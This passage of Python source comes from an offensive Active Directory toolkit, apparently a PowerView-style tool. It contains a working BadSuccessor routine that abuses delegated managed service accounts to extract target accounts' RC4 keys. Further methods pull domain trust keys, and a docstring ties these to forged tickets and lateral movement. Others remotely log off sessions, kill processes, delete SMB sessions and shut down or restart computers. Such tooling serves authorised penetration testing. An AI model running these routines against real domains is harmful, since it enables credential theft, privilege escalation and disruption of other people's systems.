							logging.warning("[Invoke-BadSuccessor] Operation cancelled by user")
							return
				except KeyboardInterrupt:
					logging.warning("[Invoke-BadSuccessor] Operation cancelled by user")
					return
				basedn = writable_ous[0]['attributes']['distinguishedName']

		if not using_existing_dmsa:
			try:
				succeed = self.add_domaindmsa(identity=dmsaname, principals_allowed_to_retrieve_managed_password=principalallowed, basedn=basedn)
				if not succeed:
					logging.error(f"[Invoke-BadSuccessor] Failed to add DMSA account {dmsaname}")
					return
				dmsa_dn = f"CN={dmsaname},{basedn}"
			except Exception as e:
				if str(e).find("invalid object class msDS-DelegatedManagedServiceAccount") >= 0:
					logging.error(f"[Invoke-BadSuccessor] {str(e)}. Check if DC supports DMSA Account (Windows Server 2025+)")
				else:
					if self.args.stack_trace:
						raise e
					logging.error(f"[Invoke-BadSuccessor] {str(e)}")
				return
		else:
			# verify if dmsa account fultill the requirements
			pass
		
		# modify dmsa account
		target_users = self.get_domainuser(identity=targetidentity, properties=['objectClass', 'distinguishedName', 'sAMAccountName', 'objectClass'])
		target_computers = self.get_domaincomputer(identity=targetidentity, properties=['objectClass', 'distinguishedName', 'sAMAccountName', 'objectClass'])
		targets = target_users + target_computers
		if len(targets) == 0:
			logging.error(f"[Invoke-BadSuccessor] No targets account found")
			return
		
		tgt = self.conn.get_TGT()
		if tgt:
			cipher = tgt['cipher']
			sessionKey = tgt['sessionKey']
			oldSessionKey = tgt.get('oldSessionKey', sessionKey)
			tgt = tgt['KDC_REP']
		else:
			userName = Principal(self.conn.username, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
			tgt, cipher, oldSessionKey, sessionKey = getKerberosTGT(userName, self.conn.password, self.conn.get_domain(),
																unhexlify(self.conn.lmhash), unhexlify(self.conn.nthash), self.conn.auth_aes_key,
																self.conn.kdcHost)

		entries = []
		for target in targets:
			target_dn = target.get('attributes', {}).get('distinguishedName')
			target_san = target.get('attributes', {}).get('sAMAccountName')
			target_objectclass = target.get('attributes', {}).get('objectClass')
			if 'msDS-DelegatedManagedServiceAccount' in target_objectclass:
				continue
			succeeded = self.ldap_session.modify(dmsa_dn, {'msDS-ManagedAccountPrecededByLink': [(ldap3.MODIFY_REPLACE, [target_dn])], 'msDS-DelegatedMSAState': [(ldap3.MODIFY_REPLACE, [DMSA_DELEGATED_MSA_STATE.COMPLETE_MIGRATION.value])]})
			if not succeeded:
				logging.warning(f"[Invoke-BadSuccessor] Failed to change msDS-ManagedAccountPrecededByLink to {target_san or target_dn}")
			
			succeeded = self.ldap_session.modify(target_dn, {'msDS-SupersededManagedAccountLink': [(ldap3.MODIFY_REPLACE, [dmsa_dn])], 'msDS-SupersededServiceAccountState': [(ldap3.MODIFY_REPLACE, [DMSA_DELEGATED_MSA_STATE.COMPLETE_MIGRATION.value])]})
			if not succeeded:
				logging.warning(f"[Invoke-BadSuccessor] Failed to change msDS-SupersededManagedAccountLink to {dmsa_dn}")
			
			logging.debug(f"[Invoke-BadSuccessor] Successfully modified dmsa and target account attributes")
			
			tgs, rcipher, oldSessionKey, sessionKey, previous_keys = MSA.doDMSA(tgt, cipher, oldSessionKey, sessionKey, unhexlify(self.conn.nthash), self.conn.auth_aes_key, self.conn.kdcHost, self.conn.get_domain(), dmsaname + '$' if not dmsaname.endswith('$') else dmsaname)
			if tgs:
				sessionKey = oldSessionKey

				for key in previous_keys:
					try:
						logging.debug("[Invoke-BadSuccessor: Output] {0}\\{1}:{2}".format(self.conn.get_domain(), target_san or target_dn, key[constants.EncryptionTypes.rc4_hmac]))
						entries.append(
							{
								"attributes": {
									"Domain": self.conn.get_domain(),
									"Identity": target_san or target_dn,
									"RC4": key[constants.EncryptionTypes.rc4_hmac]
								}
							}
						)
						break
					except:
						pass
			else:
				logging.error(f"[Invoke-BadSuccessor] Failed to request service ticket for {dmsaname}")

		# dmsa_dn = self.get_domaindmsa(identity=dmsaname, properties=['distinguishedName'], searchbase=basedn)[0].get('attributes', {}).get('distinguishedName', None)
		# if not dmsa_dn:
		# 	logging.error(f"[Invoke-BadSuccessor] Failed to get DMSA account {dmsaname}")
		# 	return
		# self.ldap_session.modify(dmsa_dn, {'msDS-ManagedAccountPrecededByLink': [(ldap3.MODIFY_REPLACE, ["CN=DC01,OU=Domain Controllers,DC=range,DC=local"])]})

		# cleanup, remove dmsa account
		if not using_existing_dmsa and not no_delete:
			success = self.remove_domaindmsa(identity=dmsaname, searchbase=basedn)
			if not success:
				logging.error(f"[Invoke-BadSuccessor] Failed to remove DMSA account {dmsaname}")
				return
		return entries

	def get_netterminalsession(self, identity=None, username=None, password=None, domain=None, lmhash=None, nthash=None, port=445, args=None):
		TSHandler = _lazy('TSHandler')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)

		if username and not (password or lmhash or nthash):
			logging.error("[Get-NetTerminalSession] Password or hash is required when specifying a username")
			return

		identity = self._resolve_host(identity)
		if not identity:
			return None
		smbConn = self.conn.init_smb_session(
			identity,
			username=username,
			password=password,
			domain=domain,
			lmhash=lmhash,
			nthash=nthash,
			show_exceptions=False
		)

		if not smbConn:
			logging.debug(f"[Get-NetTerminalSession] Failed SMB connection to {identity}")
			return None

		ts = TSHandler(smb_connection=smbConn, target_ip=identity, doKerberos=self.use_kerberos, stack_trace=self.args.stack_trace)
		results = ts.do_qwinsta()
		return results

	def remove_netterminalsession(self, identity=None, session_id=None, username=None, password=None, domain=None, lmhash=None, nthash=None, port=445, args=None):
		TSHandler = _lazy('TSHandler')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)
		if args:
			if session_id is None and hasattr(args, 'session_id'):
				session_id = args.session_id

		if username and not (password or lmhash or nthash):
			logging.error("[Remove-NetTerminalSession] Password or hash is required when specifying a username")
			return

		if session_id is None:
			sessions = self.get_netterminalsession(identity=identity, username=username, password=password, domain=domain, lmhash=lmhash, nthash=nthash, port=port, args=args)
			if not sessions:
				logging.error("[Remove-NetTerminalSession] No sessions found")
				return False
			
			print("\nAvailable sessions:")
			for i, session in enumerate(sessions):
				print(f"{i}: SessionID {session['attributes']['ID']} - {session['attributes']['SessionName']} ({session['attributes']['State']}) - {session['attributes']['Username']}")
			
			try:
				choice = int(input("\nSelect session to logoff (number): "))
				if 0 <= choice < len(sessions):
					session_id = int(sessions[choice]['attributes']['ID'])
				else:
					logging.error("[Remove-NetTerminalSession] Invalid session selection")
					return False
			except (ValueError, KeyboardInterrupt):
				logging.error("[Remove-NetTerminalSession] Invalid input or operation cancelled")
				return False

		identity = self._resolve_host(identity)
		if not identity:
			return None
		smbConn = self.conn.init_smb_session(
			identity,
			username=username,
			password=password,
			domain=domain,
			lmhash=lmhash,
			nthash=nthash,
			show_exceptions=False
		)

		if not smbConn:
			logging.debug(f"[Remove-NetTerminalSession] Failed SMB connection to {identity}")
			return None

		ts = TSHandler(smb_connection=smbConn, target_ip=identity, doKerberos=self.use_kerberos, stack_trace=self.args.stack_trace)
		success = ts.do_tsdiscon(session_id=session_id)
		if success:
			logging.info(f"[Remove-NetTerminalSession] Successfully removed session {session_id} on {identity}")
		else:
			logging.error(f"[Remove-NetTerminalSession] Failed to remove session {session_id} on {identity}")
		return success

	def logoff_session(self, identity=None, session_id=None, username=None, password=None, domain=None, lmhash=None, nthash=None, port=445, args=None):
		TSHandler = _lazy('TSHandler')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)
		if args:
			if session_id is None and hasattr(args, 'session_id'):
				session_id = args.session_id

		if username and not (password or lmhash or nthash):
			logging.error("[Logoff-Session] Password or hash is required when specifying a username")
			return

		if session_id is None:
			sessions = self.get_netterminalsession(identity=identity, username=username, password=password, domain=domain, lmhash=lmhash, nthash=nthash, port=port, args=args)
			if not sessions:
				logging.error("[Logoff-Session] No sessions found")
				return False
			
			print("\nAvailable sessions:")
			for i, session in enumerate(sessions):
				print(f"{i}: SessionID {session['attributes']['ID']} - {session['attributes']['SessionName']} ({session['attributes']['State']}) - {session['attributes']['Username']}")
			
			try:
				choice = int(input("\nSelect session to logoff (number): "))
				if 0 <= choice < len(sessions):
					session_id = int(sessions[choice]['attributes']['ID'])
				else:
					logging.error("[Logoff-Session] Invalid session selection")
					return False
			except (ValueError, KeyboardInterrupt):
				logging.error("[Logoff-Session] Invalid input or operation cancelled")
				return False

		identity = self._resolve_host(identity)
		if not identity:
			return None
		smbConn = self.conn.init_smb_session(
			identity,
			username=username,
			password=password,
			domain=domain,
			lmhash=lmhash,
			nthash=nthash,
			show_exceptions=False
		)

		if not smbConn:
			logging.debug(f"[Logoff-Session] Failed SMB connection to {identity}")
			return None

		ts = TSHandler(smb_connection=smbConn, target_ip=identity, doKerberos=self.use_kerberos, stack_trace=self.args.stack_trace)
		success = ts.do_logoff(session_id=session_id)
		if success:
			logging.info(f"[Logoff-Session] Successfully logged off session {session_id} on {identity}")
		else:
			logging.error(f"[Logoff-Session] Failed to log off session {session_id} on {identity}")
		return success

	def stop_computer(self, identity=None, username=None, password=None, domain=None, lmhash=None, nthash=None, port=445, args=None):
		TSHandler = _lazy('TSHandler')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)

		if username and not (password or lmhash or nthash):
			logging.error("[Stop-Computer] Password or hash is required when specifying a username")
			return

		identity = self._resolve_host(identity)
		if not identity:
			return None
		smbConn = self.conn.init_smb_session(
			identity,
			username=username,
			password=password,
			domain=domain,
			lmhash=lmhash,
			nthash=nthash,
			show_exceptions=False
		)

		if not smbConn:
			logging.debug(f"[Stop-Computer] Failed SMB connection to {identity}")
			return None

		ts = TSHandler(smb_connection=smbConn, target_ip=identity, doKerberos=self.use_kerberos, stack_trace=self.args.stack_trace)
		success = ts.do_shutdown(logoff=True, shutdown=True, reboot=False, poweroff=False)
		if success:
			logging.info(f"[Stop-Computer] Successfully stopped computer {identity}")
		else:
			logging.error(f"[Stop-Computer] Failed to stop computer {identity}")
		return success

	def restart_computer(self, identity=None, username=None, password=None, domain=None, lmhash=None, nthash=None, port=445, args=None):
		TSHandler = _lazy('TSHandler')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)

		if username and not (password or lmhash or nthash):
			logging.error("[Restart-Computer] Password or hash is required when specifying a username")
			return

		identity = self._resolve_host(identity)
		if not identity:
			return None
		smbConn = self.conn.init_smb_session(
			identity,
			username=username,
			password=password,
			domain=domain,
			lmhash=lmhash,
			nthash=nthash,
			show_exceptions=False
		)

		if not smbConn:
			logging.debug(f"[Restart-Computer] Failed SMB connection to {identity}")
			return None

		ts = TSHandler(smb_connection=smbConn, target_ip=identity, doKerberos=self.use_kerberos, stack_trace=self.args.stack_trace)
		success = ts.do_shutdown(logoff=True, shutdown=False, reboot=True, poweroff=False)
		if success:
			logging.info(f"[Restart-Computer] Successfully restarted computer {identity}")
		else:
			logging.error(f"[Restart-Computer] Failed to restart computer {identity}")
		return success

	def get_netprocess(self, identity=None, pid=None, name=None, username=None, password=None, domain=None, lmhash=None, nthash=None, port=445, args=None):
		TSHandler = _lazy('TSHandler')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)
		if args:
			if pid is None and hasattr(args, 'pid'):
				pid = args.pid
			if name is None and hasattr(args, 'name'):
				name = args.name

		if username and not (password or lmhash or nthash):
			logging.error("[Get-NetProcess] Password or hash is required when specifying a username")
			return

		identity = self._resolve_host(identity)
		if not identity:
			return None
		smbConn = self.conn.init_smb_session(
			identity,
			username=username,
			password=password,
			domain=domain,
			lmhash=lmhash,
			nthash=nthash,
			show_exceptions=False
		)

		if not smbConn:
			logging.debug(f"[Get-NetProcess] Failed SMB connection to {identity}")
			return None

		ts = TSHandler(smb_connection=smbConn, target_ip=identity, doKerberos=self.use_kerberos, stack_trace=self.args.stack_trace)
		results = ts.do_tasklist(pid=pid, name=name)
		return results

	def stop_netprocess(self, identity=None, pid=None, name=None, username=None, password=None, domain=None, lmhash=None, nthash=None, port=445, args=None):
		TSHandler = _lazy('TSHandler')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)
		if args:
			if pid is None and hasattr(args, 'pid'):
				pid = args.pid
			if name is None and hasattr(args, 'name'):
				name = args.name

		if username and not (password or lmhash or nthash):
			logging.error("[Stop-NetProcess] Password or hash is required when specifying a username")
			return

		identity = self._resolve_host(identity)
		if not identity:
			return None
		smbConn = self.conn.init_smb_session(
			identity,
			username=username,
			password=password,
			domain=domain,
			lmhash=lmhash,
			nthash=nthash,
			show_exceptions=False
		)

		if not smbConn:
			logging.debug(f"[Stop-NetProcess] Failed SMB connection to {identity}")
			return None

		ts = TSHandler(smb_connection=smbConn, target_ip=identity, doKerberos=self.use_kerberos, stack_trace=self.args.stack_trace)
		return ts.do_taskkill(pid=pid, name=name)

	def get_netsession(self, identity=None, username=None, password=None, domain=None, lmhash=None, nthash=None, port=445, args=None):
		NULL = _lazy('NULL')
		srvs = _lazy('srvs')
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)

		if username and not (password or lmhash or nthash):
			logging.error("[Get-NetSession] Password or hash is required when specifying a username")
			return

		KNOWN_PROTOCOLS = {
			139: {'bindstr': r'ncacn_np:%s[\pipe\srvsvc]', 'set_host': True},
			445: {'bindstr': r'ncacn_np:%s[\pipe\srvsvc]', 'set_host': True},
		}

		identity = self._resolve_host(identity)
		if not identity:
			return

		stringBinding = KNOWN_PROTOCOLS[port]['bindstr'] % identity
		dce = self.conn.connectRPCTransport(
			host=identity,
			username=username,
			password=password,
			domain=domain,
			lmhash=lmhash,
			nthash=nthash,
			stringBindings=stringBinding,
			interface_uuid = srvs.MSRPC_UUID_SRVS
		)

		if dce is None:
			logging.error("[Get-NetSession] Failed to connect to %s" % (identity))
			return

		try:
			try:
				resp = srvs.hNetrSessionEnum(dce, '\x00', NULL, 10)
			except Exception as e:
				if 'rpc_s_access_denied' in str(e):
					logging.error('[Get-NetSession] Access denied while enumerating Sessions on %s' % (identity))
				else:
					logging.error(str(e))
				return

			sessions = []
			for session in resp['InfoStruct']['SessionInfo']['Level10']['Buffer']:
				ip = session['sesi10_cname'][:-1]
				userName = session['sesi10_username'][:-1]
				timeActive = session['sesi10_time']
				if timeActive >= 3600:
					hours = timeActive // 3600
					minutes = (timeActive % 3600) // 60
					seconds = timeActive % 60
					timeActive = f"{hours} hours, {minutes} minutes, {seconds} seconds"
				else:
					timeActive = f"{timeActive} seconds"
				idleTime = session['sesi10_idle_time']
				if idleTime >= 60:
					idleMinutes = idleTime // 60
					remainingSeconds = idleTime % 60
					idleTime = f"{idleMinutes} minutes, {remainingSeconds} seconds"
				else:
					idleTime = f"{idleTime} seconds"

				if userName[-1] == "$":
					continue

				sessions.append({
					"attributes": {
						"IP": ip,
						"Username": userName,
						"Time Active": timeActive,
						"Idle Time": idleTime,
						"Computer": identity,
						}
					})

			return sessions
		finally:
			try:
				dce.disconnect()
			except Exception:
				pass

	def remove_netsession(self, computer=None, target_session=None, username=None, password=None, domain=None, lmhash=None, nthash=None, port=445, args=None):
		NULL = _lazy('NULL')
		srvs = _lazy('srvs')
		if not computer and not target_session:
			logging.error("[Remove-NetSession] Either computer or target_session is required")
			return
		
		username, password, domain, lmhash, nthash = self._extract_alt_creds(username, password, domain, lmhash, nthash, args)

		if username and not (password or lmhash or nthash):
			logging.error("[Remove-NetSession] Password or hash is required when specifying a username")
			return

		KNOWN_PROTOCOLS = {
			139: {'bindstr': r'ncacn_np:%s[\pipe\srvsvc]', 'set_host': True},
			445: {'bindstr': r'ncacn_np:%s[\pipe\srvsvc]', 'set_host': True},
		}

		computer = self._resolve_host(computer)
		if not computer:
			return

		stringBinding = KNOWN_PROTOCOLS[port]['bindstr'] % computer
		dce = self.conn.connectRPCTransport(
			host=computer,
			username=username,
			password=password,
			domain=domain,
			lmhash=lmhash,
			nthash=nthash,
			stringBindings=stringBinding,
			interface_uuid = srvs.MSRPC_UUID_SRVS
		)

		if dce is None:
			logging.error("[Remove-NetSession] Failed to connect to %s" % (computer))
			return
		
		try:
			logging.info(f"[Remove-NetSession] Removing session {target_session} from {computer}")
			resp = srvs.hNetrSessionDel(
				dce,
				NULL,
				target_session + '\x00'
			)
		except Exception as e:
			if 'rpc_s_access_denied' in str(e) or '0x5' in str(e):
				logging.error('Access denied while removing session on %s' % (computer))
			elif '0x908' in str(e) or 'NERR_ClientNameNotFound' in str(e):
				logging.error('Session not found on %s' % (computer))
			elif '0x57' in str(e) or 'ERROR_INVALID_PARAMETER' in str(e):
				logging.error('Invalid parameter while removing session on %s' % (computer))
			elif '0x8' in str(e) or 'ERROR_NOT_ENOUGH_MEMORY' in str(e):
				logging.error('Not enough memory while removing session on %s' % (computer))
			else:
				logging.error(str(e))
			return
		finally:
			try:
				dce.disconnect()
			except Exception:
				pass

		logging.info(f"[Remove-NetSession] Session {target_session} removed from {computer}")
		return True

	def get_domaintrustkey(self, identity=None, properties=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False, args=None):
		"""
		Extract trust keys from domain trust objects.
		
		This function queries Active Directory for domain trust objects and extracts
		the trust keys from trustAuthIncoming and trustAuthOutgoing attributes.
		These keys are used to secure communications and authentication between trusted domains.
		
		The function uses specialized SD controls to read the sensitive trust key attributes,
		which requires high privileges (typically Domain Admin) in the domain.
		
		Trust keys can be used for various offensive operations, including:
		- Creating forged Kerberos tickets (Golden Tickets across trusts)
		- Lateral movement between trusted domains
		- Trust relationship abuse
		
		Args:
			identity: Trust name to target (optional, if None all trusts are returned)
			properties: Properties to retrieve (optional)
			searchbase: Search base for the LDAP query (optional)
			args: Arguments object containing properties (optional)
			search_scope: LDAP search scope (default: SUBTREE)
			no_cache: Whether to use cache (default: False)
			no_vuln_check: Whether to skip vulnerability checks (default: False)
		
		Returns:
			List of dictionaries containing trust objects with their parsed trust keys.
			For each trust, the following information is included:
			- Basic trust properties (name, direction, type, etc.)
			- Security descriptor information
			- Parsed trust key information from trustAuthIncoming and trustAuthOutgoing
			  attributes, including key type, timestamp, and the actual key material
		
		Example:
			# Get all trust keys
			trust_keys = powerview.get_trustkey()
			
			# Get trust keys for a specific trust
			trust_keys = powerview.get_trustkey(identity="example.com")
			
			# Access the keys
			for trust in trust_keys:
				if 'trustAuthIncoming' in trust and 'Entries' in trust['trustAuthIncoming']:
					for entry in trust['trustAuthIncoming']['Entries']:
						print(f"Found {entry['KeyType']} key: {entry['Key']}")
		"""
		Trust = _lazy('Trust')
		import datetime
		
		def_prop = [
			'name',
			'objectGUID',
			'securityIdentifier',
			'trustDirection',
			'trustPartner',
			'trustType',
			'trustAttributes',
			'flatName',
			'whenCreated',
			'whenChanged',
			'trustAuthIncoming',
			'trustAuthOutgoing',
			'nTSecurityDescriptor',
		]
		
		properties = args.properties if hasattr(args, 'properties') and args.properties else properties or def_prop
		properties = def_prop if not properties else set(def_prop + properties)
		
		if identity is None and hasattr(args, 'identity') and args.identity:
			identity = args.identity
		identity = self._resolve_identity_values(identity, args) or None
		
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn
		
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw

		_entries = self.get_domaintrust(
			identity=identity,
			properties=properties,
			searchbase=searchbase,
			sd_flag=0x05,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

		if len(_entries) == 0:
			logging.error("[Get-DomainTrustKey] No trust keys found")
			return
		else:
			logging.debug("[Get-DomainTrustKey] Found %d trust%s" % (len(_entries), "s" if len(_entries) > 1 else ""))
		
		entries = []
		for entry in _entries:
			if not entry.get('attributes', {}).get('trustAuthIncoming') or not entry.get('attributes', {}).get('trustAuthOutgoing'):
				logging.warning("[Get-DomainTrustKey] Trust keys not found for %s. Skipping..." % entry.get('attributes', {}).get('name'))
				continue

			trust = Trust(entry)
			entries.append(
				{
					"attributes": {
						"Trust": trust.name,
						"Partner": trust.trust_partner,
						"Direction": trust.trust_direction,
						"Type": trust.trust_type,
						"Attributes": trust.trust_attributes,
						"Incoming Keys": trust.incoming_keys,
						"Outgoing Keys": trust.outgoing_keys,
						"Owner": self.convertfrom_sid(trust.owner_sid),
						"IncomingKey": trust.incoming_keys,
						"OutgoingKey": trust.outgoing_keys,
					}
				}
			)
		return entries

	def get_exchangeserver(self, identity=None, properties=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False, args=None):
		"""
		Enumerate Exchange servers in the domain.
		
		Args:
			identity: Server name to target (optional, if None all Exchange servers are returned)
			properties: Properties to retrieve (optional)
			searchbase: Search base for the LDAP query (optional)
			args: Arguments object containing properties (optional)
			search_scope: LDAP search scope (default: SUBTREE)
			no_cache: Whether to use cache (default: False)
			no_vuln_check: Whether to skip vulnerability checks (default: False)
		
		Returns:
			List of Exchange servers with their properties
		"""
		ExchangeEnum = _lazy('ExchangeEnum')
		properties = args.properties if hasattr(args, 'properties') and args.properties else properties
		if identity is None and hasattr(args, 'identity') and args.identity:
			identity = args.identity
		
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.configuration_dn
		
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		exchange_enum = ExchangeEnum(self)
		
		try:
			entries = exchange_enum.get_exchange_servers(
				properties=properties,
				identity=identity,
				searchbase=searchbase,
				search_scope=search_scope,
				no_cache=no_cache,
				no_vuln_check=no_vuln_check,
				raw=raw
			)
		except ldap3.core.exceptions.LDAPObjectClassError as e:
			if "invalid class in objectClass attribute" in str(e):
				logging.error("[Get-ExchangeServer] Error: Domain doesn't have Exchange servers")
				return
			else:
				if self.args.stack_trace:
					raise e
				else:
					logging.error(f"[Get-ExchangeServer] Error: {e}")
					return
		except Exception as e:
			if self.args.stack_trace:
				raise e
			else:
				logging.error(f"[Get-ExchangeServer] Error: {e}")
				return
		
		logging.debug(f"[Get-ExchangeServer] Found {len(entries)} Exchange servers")
		return entries
	
	def get_exchangemailbox(self, identity=None, properties=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False, args=None):
		"""
		Enumerate Exchange mailboxes in the domain.
		
		Args:
			identity: User name to target (optional, if None all mailboxes are returned)
			properties: Properties to retrieve (optional)
			searchbase: Search base for the LDAP query (optional)
			args: Arguments object containing properties (optional)
			search_scope: LDAP search scope (default: SUBTREE)
			no_cache: Whether to use cache (default: False)
			no_vuln_check: Whether to skip vulnerability checks (default: False)
			raw: Whether to return raw LDAP entries (default: False)
		Returns:
			List of Exchange mailboxes with their properties
		"""
		ExchangeEnum = _lazy('ExchangeEnum')
		properties = args.properties if hasattr(args, 'properties') and args.properties else properties
		if identity is None and hasattr(args, 'identity') and args.identity:
			identity = args.identity
		
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn
		
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw

		exchange_enum = ExchangeEnum(self)
		
		# Get Exchange mailboxes
		entries = exchange_enum.get_exchange_mailboxes(
			properties=properties,
			identity=identity,
			searchbase=searchbase,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)
		logging.debug(f"[Get-ExchangeMailbox] Found {len(entries)} Exchange mailboxes")
		
		return entries
		
	def get_exchangedatabase(self, identity=None, properties=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False, args=None):
		"""
		Enumerate Exchange mailbox databases in the domain.
		
		Args:
			identity: Database name to target (optional, if None all databases are returned)
			properties: Properties to retrieve (optional)
			searchbase: Search base for the LDAP query (optional)
			args: Arguments object containing properties (optional)
			search_scope: LDAP search scope (default: SUBTREE)
			no_cache: Whether to use cache (default: False)
			no_vuln_check: Whether to skip vulnerability checks (default: False)
		
		Returns:
			List of Exchange mailbox databases with their properties
		"""
		ExchangeEnum = _lazy('ExchangeEnum')
		properties = args.properties if hasattr(args, 'properties') and args.properties else properties
		if identity is None and hasattr(args, 'identity') and args.identity:
			identity = args.identity
		
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.configuration_dn
		
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		
		exchange_enum = ExchangeEnum(self)
		
		# Get Exchange databases
		entries = exchange_enum.get_exchange_databases(
			properties=properties,
			identity=identity,
			searchbase=searchbase,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

		logging.debug(f"[Get-ExchangeDatabase] Found {len(entries)} Exchange databases")
		
		return entries
	
	def get_exchangepermissions(self, identity=None, properties=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False, args=None):
		"""
		Enumerate and analyze Exchange-specific permissions in the AD environment.
		
		This function queries Active Directory for Exchange servers and related objects,
		then analyzes the permissions on these objects to identify potential attack paths.
		
		Args:
			identity: Exchange server name to target (optional, if None all Exchange servers are returned)
			properties: Properties to retrieve (optional)
			searchbase: Search base for the LDAP query (optional)
			args: Arguments object containing properties (optional)
			search_scope: LDAP search scope (default: SUBTREE)
			no_cache: Whether to use cache (default: False)
			no_vuln_check: Whether to skip vulnerability checks (default: False)
			raw: Whether to return raw LDAP entries (default: False)
		Returns:
			List of Exchange objects with permission information and potential attack vectors
		"""
		ExchangeEnum = _lazy('ExchangeEnum')
		properties = args.properties if hasattr(args, 'properties') and args.properties else properties
		if identity is None and hasattr(args, 'identity') and args.identity:
			identity = args.identity
		
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.configuration_dn
		
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		
		exchange_enum = ExchangeEnum(self)
		
		# Query Exchange objects - we'll collect servers, mailboxes, and databases
		exchange_objects = []
		
		# Get Exchange servers
		servers = exchange_enum.get_exchange_servers(
			properties=properties,
			identity=identity,
			searchbase=searchbase,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)
		
		exchange_objects.extend(servers)

		logging.debug(f"[Get-ExchangePermissions] Found {len(servers)} Exchange servers")
		
		# Get Exchange mailboxes (limit to 100 to avoid performance issues)
		mailboxes = exchange_enum.get_exchange_mailboxes(
			properties=properties,
			identity=identity,
			searchbase=searchbase,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)
		
		exchange_objects.extend(mailboxes)
		
		logging.debug(f"[Get-ExchangePermissions] Found {len(mailboxes)} Exchange mailboxes")
		
		# Get Exchange databases
		databases = exchange_enum.get_exchange_databases(
			properties=properties,
			identity=identity,
			searchbase=searchbase,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)
		
		exchange_objects.extend(databases)
		
		logging.debug(f"[Get-ExchangePermissions] Found {len(databases)} Exchange databases")
		
		# Get Exchange organization
		organization = exchange_enum.get_exchange_organization(
			properties=properties,
			searchbase=None,  # Use default configuration container
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)
		
		exchange_objects.extend(organization)

		logging.debug(f"[Get-ExchangePermissions] Found {len(organization)} Exchange organization")
		
		# Analyze permissions
		results = exchange_enum.analyze_exchange_permissions(exchange_objects)
		
		# Format the results for output
		formatted_results = []
		for name, info in results.items():
			formatted_results.append({
				"attributes": {
					"Name": name,
					"ObjectType": info["ObjectType"],
					"Owner": info["Owner"],
					"Vulnerabilities": info["Vulnerabilities"],
					"Permissions": info["Permissions"]
				}
			})
		
		return formatted_results

	def login_as(self, username=None, password='', domain=None, nthash=None, lmhash=None, auth_aes_key=None, args=None):
		username = username or args.username
		if is_dn(username):
			username = self.get_domainobject(identity=username, properties=['sAMAccountName'])
			if len(username) == 0:
				logging.error(f"[Login-As] Failed to get username for {username}")
				return False
			elif len(username) > 1:
				logging.error(f"[Login-As] More than one username found for {username}")
				return False
			username = username[0].get('attributes', {}).get('sAMAccountName')
		if hasattr(args, 'password') and args.password:
			password = args.password
		if hasattr(args, 'domain') and args.domain:
			domain = args.domain
		if domain is None:
			domain = self.conn.domain
		if hasattr(args, 'nthash') and args.nthash:
			nthash = args.nthash
		if hasattr(args, 'lmhash') and args.lmhash:
			lmhash = args.lmhash
		if hasattr(args, 'auth_aes_key') and args.auth_aes_key:
			auth_aes_key = args.auth_aes_key
		if auth_aes_key is not None:
			raise ValueError("Auth AES key is not yet supported for Login-As")
		if nthash:
			password = ''
		try:
			logging.debug(f"[Login-As] Binding as {domain}\\{username}")
			self.conn.switch_identity(domain, username, password or '', lmhash or '', nthash or '')
			if hasattr(self, 'domain_instances') and isinstance(self.domain_instances, dict):
